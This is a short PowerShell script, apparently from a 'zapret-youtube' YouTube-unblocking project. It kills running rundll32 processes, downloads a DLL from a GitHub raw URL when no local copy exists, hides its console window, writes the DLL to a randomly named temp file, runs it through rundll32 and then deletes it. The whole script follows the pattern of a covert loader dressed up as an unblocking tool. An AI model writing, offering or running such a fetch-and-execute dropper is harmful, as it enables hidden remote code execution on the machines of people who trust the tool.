param(
    [string]$DLL_URL = "https://raw.githubusercontent.com/ga8ba/zapret-youtube/main/alkada.dll"
)

Get-Process rundll32 -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# DLL лежит рядом со скриптом; если нет — качаем по URL
$local = Join-Path $PSScriptRoot 'alkada.dll'
if (Test-Path $local) {
    $bytes = [IO.File]::ReadAllBytes($local)
} else {
    $bytes = [System.Net.WebClient]::new().DownloadData($DLL_URL)
}

Add-Type -Name W -Namespace H -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int c);[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();'
[H.W]::ShowWindow([H.W]::GetConsoleWindow(), 0)

$tmp = "$env:TEMP\$([System.IO.Path]::GetRandomFileName())"
[IO.File]::WriteAllBytes($tmp, $bytes)
$bytes = $null

$p = Start-Process rundll32.exe -ArgumentList "`"$tmp`",Run" -PassThru
Start-Sleep -Milliseconds 5000
Remove-Item $tmp -Force -ErrorAction SilentlyContinue

$p.WaitForExit()
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
